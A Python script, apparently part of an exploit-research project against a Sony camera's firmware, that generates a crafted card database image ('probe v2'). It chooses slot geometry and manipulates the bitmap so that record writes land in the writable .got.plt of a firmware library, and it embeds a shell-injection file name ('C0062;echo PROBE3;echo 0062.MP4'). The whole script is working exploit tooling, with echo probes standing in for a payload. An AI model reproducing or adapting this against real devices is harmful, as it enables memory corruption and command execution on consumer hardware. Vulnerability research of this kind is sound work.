#!/usr/bin/env python3
"""探针卡 v2 DB — 位图控槽 + 冷槽密集落点 + flush 信息泄露

v1 教训: binary@0x429b57 六槽有活跃调用者 → 插卡即死。
v2 设计:
  - hint = idx_bin (扫描起点), 位图让 binary/array/str 落在连续冷槽
  - 四落点 (binary 40B / array 32B / str×2 160B) 全部经调用图热集过滤
  - array 数据 = 探针标记 (非指针)
  - SearchStringRecord 预期命中 idx2 (v10 配方) → 字符串槽写大概率不发生 (保险起见仍选冷区)

几何由 GEOM 字典注入 (最终值等 glm 全槽分级后确定, 当前 = C2 候选)
"""
import struct, sys, hashlib
sys.path.insert(0, '/home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card')
import gen_db

# ── 几何 (v3: v10 实证带外唯一安全方案 — 双冷段 + 位图跳位) ──
GEOM = dict(
    R     = 0x113,      # 275, 奇数 ✓
    IDX   = 5986457,    # binary 槽 = hint
    IDX_ARR= 5986497,   # array 槽 (位图跳位: IDX+1..IDX_ARR-1 置位跳过)
    DELTA = 0x61de8000,
)
R, IDX, IDX_ARR, DELTA = GEOM['R'], GEOM['IDX'], GEOM['IDX_ARR'], GEOM['DELTA']
COUNT = ((IDX_ARR + 64) >> 6) << 6
HINT = IDX
PROBE_OFF = 0x10000 + IDX * R

ZONES = []
for tag, i, sz in [('binary',IDX,40),('array',IDX_ARR,32)]:
    w = 0x10000+i*R+0xc-DELTA
    ZONES.append((tag,w,sz))
    assert 0x429000 <= w and w+sz < 0x42db30, f'{tag} 落点 {w:#x} 超出可写 .got.plt!'
# binary 冷段 [0x42ac58,0x42ac90]: memory::init/DmacLib::MakeDma/getopt_long/VpgManager/ClearUseThnmbnail/GetTakeCopyCount/ioctl
# array 冷段: __cxa_pure_virtual/__read_chk/RateCheck/capidtbl::Resume — 均不在暴露窗口(ConvW尾+Update尾+flush)内
assert R % 2 == 1 and R >= 0xa0 and COUNT * R < 1_700_000_000

# ── 数组数据: 探针标记 ──
ARR = bytearray(0x20)
ARR[0] = 0x50
ARR[1:9] = b'PROBE03!'
ARR[9:32] = b'\x5a' * 23

TRIG_NAME = "C0062;echo PROBE3;echo 0062.MP4"
CLIP_DIR = "/PRIVATE/M4ROOT/CLIP"
MAIN = f"{CLIP_DIR}/{TRIG_NAME}".encode()
assert len(MAIN) + 3 <= 148 and MAIN[-8:-4] == b"0062"

def build():
    img = bytearray(gen_db.FILESIZE)
    img[0:16] = gen_db.MAGIC
    struct.pack_into('<H', img, 0x28, 1)
    struct.pack_into('<I', img, 0x2c, gen_db.FILESIZE)
    struct.pack_into('<I', img, 0x30, R)
    struct.pack_into('<I', img, 0x34, 0x9e)
    struct.pack_into('<I', img, 0x38, 0x94)
    struct.pack_into('<I', img, 0x3c, 0x94)
    struct.pack_into('<I', img, 0x40, 0x92)
    struct.pack_into('<I', img, 0x44, COUNT)
    struct.pack_into('<I', img, 0x7c44, HINT)

    # ── 位图 ──
    # 1) 记录占用: 0,1,2,4
    for i in (0,1,2,4):
        img[0x4000 + (i>>3)] |= 1 << (i&7)
    # 2) hint 扫描词内: bit < IDX%64 全置 (跳到 IDX 才见自由位)
    word_off = 0x4000 + (IDX>>6)*8
    bit_in_word = IDX & 63
    for b in range(bit_in_word):
        img[word_off + b//8] |= 1 << (b%8)
    # 3) 跳位: IDX+1 .. IDX_ARR-1 全置位 (binary 后扫描直接跳到 array 槽)
    for i in range(IDX+1, IDX_ARR):
        w = 0x4000 + (i>>3); b = i&7
        if w+1 >= len(img): break
        img[w] |= 1 << b
    # IDX 和 IDX_ARR 保持自由; IDX_ARR+1 之后自由(零)

    def put(idx, rtype, data, extra=b''):
        off = 0x10000 + idx * R
        img[off] = rtype & 0xf
        img[off+4:off+8] = (0x02180000 if rtype==0 else 0xffffffff).to_bytes(4,'little')
        img[off+8:off+10] = ((len(data)<<1)|1).to_bytes(2,'little')
        img[off+10:off+10+len(data)] = data
        img[off+10+len(data):off+10+len(data)+len(extra)] = extra
        struct.pack_into('<H', img, off+0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    put(0, 1, b'')
    put(2, 1, MAIN)

    off = 0x10000 + R
    rec = bytearray(0xa0)
    rec[0] = 0
    rec[4:8] = (0x02180000).to_bytes(4,'little')
    rec[8:10] = ((0x51)<<1|1).to_bytes(2,'little')
    struct.pack_into('<H', rec, 0xe, 62<<2)
    struct.pack_into('<H', rec, 0x50, 2)
    struct.pack_into('<H', rec, 0x52, 2)
    struct.pack_into('<H', rec, 0x54, 2)   # THM 失配门
    struct.pack_into('<H', rec, 0x5a, 4)
    rec[0x5f:0x7f] = b'\x11'*32
    img[off:off+0xa0] = rec
    struct.pack_into('<H', img, off+0x9e, gen_db.calc_checksum(img, off, 0x9e) % gen_db.MOD_REC)

    aoff = 0x10000 + 4*R
    arr = bytearray(0x40)
    arr[0]=3; arr[4]=2; arr[5]=0x20
    arr[0xc:0x2c] = ARR
    img[aoff:aoff+0x40] = arr
    struct.pack_into('<H', img, aoff+0x9e, gen_db.calc_checksum(img, aoff, 0x9e) % gen_db.MOD_REC)

    for i in range(15):
        struct.pack_into('<I', img, 0x7c00+4*i, gen_db.calc_checksum(img, 0x4000+i*0x400, 0x400) % gen_db.MOD_HDR)
    for cko,s,l in ((0x3FFC,0,0x3FFC),(0x7FFC,0x7C40,0x3BC),(0xBFFC,0x8000,0x3FFC),(0xFFFC,0xC000,0x3FFC)):
        struct.pack_into('<I', img, cko, gen_db.calc_checksum(img, s, l) % gen_db.MOD_HDR)
    return bytes(img)

if __name__ == "__main__":
    print('═══ 探针 v2 几何 ═══')
    print(f'R={R:#x}({R}) IDX={IDX} HINT={HINT} COUNT={COUNT} 逻辑池={COUNT*R/1e9:.2f}GB')
    for tag,w,sz in ZONES: print(f'  {tag:6s} {sz:3d}B → libmpr+{w:#x}  文件偏移 {w+DELTA:#x}')
    print(f'  位图扫描词 @ pool+{(IDX>>6)*8+0x4000:#x} ({"延伸进记录区" if (IDX>>6)*8+0x4000>=0x10000 else "头部区内"})')
    out = sys.argv[1] if len(sys.argv)>1 else '/home/choco/Downloads/20261009sony7c2/final/a7m5-re2/report/2026-11-10-root-vuln/m5card/DATABASE.PROBE3.BIN'
    img = build()
    open(out,'wb').write(img)
    rb = open(out,'rb').read()
    print(f'\n{out}: {len(img)}B sha256={hashlib.sha256(img).hexdigest()}')
    print(f'读回校验: {"OK ✓" if rb==img else "FAIL ✗"}')
    print(f'\n读回检查点: 文件应涨到 ~{COUNT*R/1e9:.2f}GB; [{PROBE_OFF:#x},+{R:#x}) 起连续4槽窗口查指针模式;')
    print(f'探针标记 PROBE03! 应在文件 {0x10000+(IDX+1)*R+0xc:#x} (array 数据)')
